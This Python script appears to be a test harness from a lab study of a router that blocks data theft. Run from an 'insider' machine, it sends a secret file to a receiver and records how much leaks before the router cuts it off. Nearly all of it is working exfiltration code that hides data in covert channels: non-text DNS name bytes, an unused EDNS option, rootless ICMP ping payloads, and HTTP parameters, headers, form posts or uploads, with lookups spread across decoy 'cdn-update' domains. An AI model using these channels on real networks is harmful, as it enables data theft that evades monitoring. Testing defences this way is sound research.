#!/usr/bin/env python3
"""Runs one theft through the router and measures how much gets out before the router blocks it.

Uses the same senders as exfil.py. When the router cuts the insider off, the next message gets no
answer after 3 tries, the run stops, and the bytes delivered so far are written down.
Needs no root: pings go through the kernel's normal ping socket.

Run on the INSIDER VM while router_guard.py --block runs on the router:
    python3 router_attack.py --channel dns --profile slow --receiver 192.168.160.131
    python3 router_attack.py --channel dns --profile slow --domains 10 --receiver 192.168.160.131
    python3 router_attack.py --channel http --profile fast --carrier form --receiver 192.168.160.131

--carrier says where the data is hidden. For dns:
    name     in a name of letters and digits, as in exfil.py
    bytes    in a name of bytes that are not text (also the number of the piece)
    behind   behind a harmless name, in an extra option of the DNS question
For http:
    cookie   as in exfil.py
    address  GET /search?id=0&q=<data>
    header   X-Client-Data: 0.<data>
    form     POST /feedback with id=0&text=<data>
    upload   the whole file, not encoded, in one POST request (the profile makes no difference)

Appends one line to results/router_runs.csv.
"""
import argparse
import base64
import csv
import fcntl
import os
import socket
import struct
import termios
import time
import urllib.request

import exfil

CARRIERS = {"dns": ["name", "bytes", "behind"], "icmp": ["ping"], "http": ["cookie", "address", "header", "form", "upload"]}


class CountingChunks(list):
    """A list that remembers how many of its chunks were delivered."""
    delivered = 0

    def __iter__(self):
        for i, chunk in enumerate(super().__iter__()):
            self.delivered = i          # asking for chunk i means chunks 0..i-1 were answered
            yield chunk
        self.delivered = len(self)


def ping_without_root(receiver, payload, seq, stats, tries=3):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_ICMP) as sock:
        sock.settimeout(2)
        for _ in range(tries):
            stats.sent += 1
            sock.sendto(struct.pack("!BBHHH", 8, 0, 0, 0, seq & 0xFFFF) + payload, (receiver, 0))
            try:
                sock.recvfrom(4096)
                return
            except socket.timeout:
                stats.retries += 1
    raise RuntimeError(f"no ping reply for packet {seq}")


def dns_sender(carrier):
    """Like exfil.send_dns, but with the data in bytes that are not text, or behind the name."""
    def send(receiver, chunks, run, delay, stats):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(2)
        exfil.dns_lookup(sock, receiver, f"s{len(chunks)}.{run}.{exfil.DOMAIN}", stats)
        for seq, chunk in enumerate(chunks):
            labels, extra = [b"www"], b""
            if carrier == "bytes":                      # 6 bits in each byte, from 128 to 191
                bits = "".join(f"{byte:08b}" for byte in seq.to_bytes(3, "big") + chunk)
                bits += "0" * (-len(bits) % 6)
                labels = [bytes(128 + int(bits[i:i + 6], 2) for i in range(0, len(bits), 6))]
            else:                                       # an EDNS option with a number that nobody uses
                option = struct.pack("!HHI", 65001, len(chunk) + 4, seq) + chunk
                extra = b"\0" + struct.pack("!HHIH", 41, 4096, 0, len(option)) + option
            name = b"".join(bytes([len(x)]) + x for x in labels + exfil.DOMAIN.encode().split(b".")) + b"\0"
            for attempt in range(3):
                stats.sent += 1
                head = struct.pack("!HHHHHH", exfil.random.randint(0, 65535), 0x100, 1, 0, 0, int(bool(extra)))
                sock.sendto(head + name + struct.pack("!HH", 1, 1) + extra, (receiver, 53))
                try:
                    sock.recvfrom(4096)
                    break
                except socket.timeout:
                    stats.retries += 1
            else:
                raise RuntimeError(f"no DNS answer for piece {seq}")
            exfil.pause(delay)
        exfil.dns_lookup(sock, receiver, f"end.{run}.{exfil.DOMAIN}", stats)
    return send


def web_sender(carrier):
    """Like exfil.send_http, but with the data in another part of the request."""
    def send(receiver, chunks, run, delay, stats):
        exfil.http_get(receiver, "/", f"_gid=S.{len(chunks)}.{run}", stats)
        for seq, chunk in enumerate(chunks):
            value = base64.urlsafe_b64encode(chunk).decode().rstrip("=")
            url, headers, form = f"http://{receiver}/news?page={seq % 20 + 1}", {"User-Agent": exfil.USER_AGENT}, None
            if carrier == "address":
                url = f"http://{receiver}/search?id={seq}&q={value}"
            elif carrier == "header":
                headers["X-Client-Data"] = f"{seq}.{value}"
            else:
                url, form = f"http://{receiver}/feedback", f"id={seq}&text={value}".encode()
            for attempt in range(3):
                stats.sent += 1
                try:
                    urllib.request.urlopen(urllib.request.Request(url, form, headers), timeout=3).read()
                    break
                except OSError:
                    stats.retries += 1
            else:
                raise RuntimeError(f"no HTTP answer for piece {seq}")
            exfil.pause(delay)
        exfil.http_get(receiver, "/", f"_gid=E.{run}", stats)
    return send


def upload(receiver, data, run, patience=5):
    """Sends the file in one POST request. Returns how many of its bytes the receiver's computer confirmed."""
    head = (f"POST /upload HTTP/1.1\r\nHost: {receiver}\r\nUser-Agent: {exfil.USER_AGENT}\r\nX-File-Name: {run}\r\n"
            f"Content-Length: {len(data)}\r\nConnection: close\r\n\r\n").encode()
    with socket.create_connection((receiver, 80), timeout=patience) as sock:
        sock.setblocking(False)
        rest, sent, confirmed, last = memoryview(head + data), 0, 0, time.time()
        while confirmed < len(head) + len(data) and time.time() - last < patience:
            try:
                sent += sock.send(rest[sent:]) if sent < len(rest) else 0
            except BlockingIOError:
                pass
            waiting = struct.unpack("i", fcntl.ioctl(sock, termios.TIOCOUTQ, b"\0" * 4))[0]    # sent, not confirmed
            if sent - waiting > confirmed:
                confirmed, last = sent - waiting, time.time()
            time.sleep(0.0005)
    return max(0, confirmed - len(head))


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--channel", required=True, choices=exfil.SENDERS)
    ap.add_argument("--profile", required=True, choices=["fast", "slow", "stealth"])
    ap.add_argument("--receiver", required=True)
    ap.add_argument("--file", default="secret.csv")
    ap.add_argument("--domains", type=int, default=1, help="DNS only: spread the chunks over this many domains")
    ap.add_argument("--carrier", choices=sum(CARRIERS.values(), []), help="where the data is hidden (default: as in exfil.py)")
    ap.add_argument("--run", help="name for this run")
    ap.add_argument("--results", default="results/router_runs.csv")
    args = ap.parse_args()
    usual = CARRIERS[args.channel][0]
    args.carrier = args.carrier or usual
    if args.carrier not in CARRIERS[args.channel]:
        ap.error(f"--carrier for {args.channel}: {', '.join(CARRIERS[args.channel])}")

    run = args.run or f"{args.channel}-{args.profile}" + (f"-{args.domains}domains" if args.domains > 1 else "") \
        + (f"-{args.carrier}" if args.carrier != usual else "")
    size, delay = exfil.PROFILES[args.channel][args.profile]
    with open(args.file, "rb") as f:
        data = f.read()
    chunks = CountingChunks(data[i:i + size] for i in range(0, len(data), size))
    exfil.ping = ping_without_root
    if args.domains > 1:
        plain_lookup, counter = exfil.dns_lookup, iter(range(10 ** 9))

        def spread_lookup(sock, receiver, name, stats, tries=3):
            label = name[:-len(exfil.DOMAIN) - 1]
            plain_lookup(sock, receiver, f"{label}.cdn-update-{next(counter) % args.domains + 1}.lab", stats, tries)

        exfil.dns_lookup = spread_lookup

    print(f"[{run}] sending {len(data)} bytes in {len(chunks)} chunks ...", flush=True)
    stats, start, outcome = exfil.Stats(), time.time(), "finished"
    send = (exfil.SENDERS[args.channel] if args.carrier == usual else
            dns_sender(args.carrier) if args.channel == "dns" else web_sender(args.carrier))
    leaked = 0
    try:
        if args.carrier == "upload":
            chunks = CountingChunks([data])
            leaked = upload(args.receiver, data, run)
            chunks.delivered = int(leaked == len(data))
            outcome = "finished" if chunks.delivered else "cut off"
        else:
            send(args.receiver, chunks, run, delay, stats)
    except (RuntimeError, OSError) as exc:
        outcome = "cut off"
        print(f"[{run}] cut off: {exc}")
    leaked = leaked or min(len(data), chunks.delivered * size)
    row = {"run": run, "channel": args.channel, "profile": args.profile, "domains": args.domains, "carrier": args.carrier,
           "bytes": len(data), "chunks": len(chunks), "chunks_delivered": chunks.delivered,
           "bytes_leaked": leaked, "percent_leaked": round(100 * leaked / len(data), 1),
           "outcome": outcome, "duration_s": round(time.time() - start, 2)}
    os.makedirs(os.path.dirname(args.results) or ".", exist_ok=True)
    is_new = not os.path.exists(args.results)
    with open(args.results, "a", newline="") as f:
        writer = csv.DictWriter(f, fieldnames=row)
        if is_new:
            writer.writeheader()
        writer.writerow(row)
    print(f"[{run}] {outcome}: {leaked} of {len(data)} bytes got out ({row['percent_leaked']}%)")


if __name__ == "__main__":
    main()
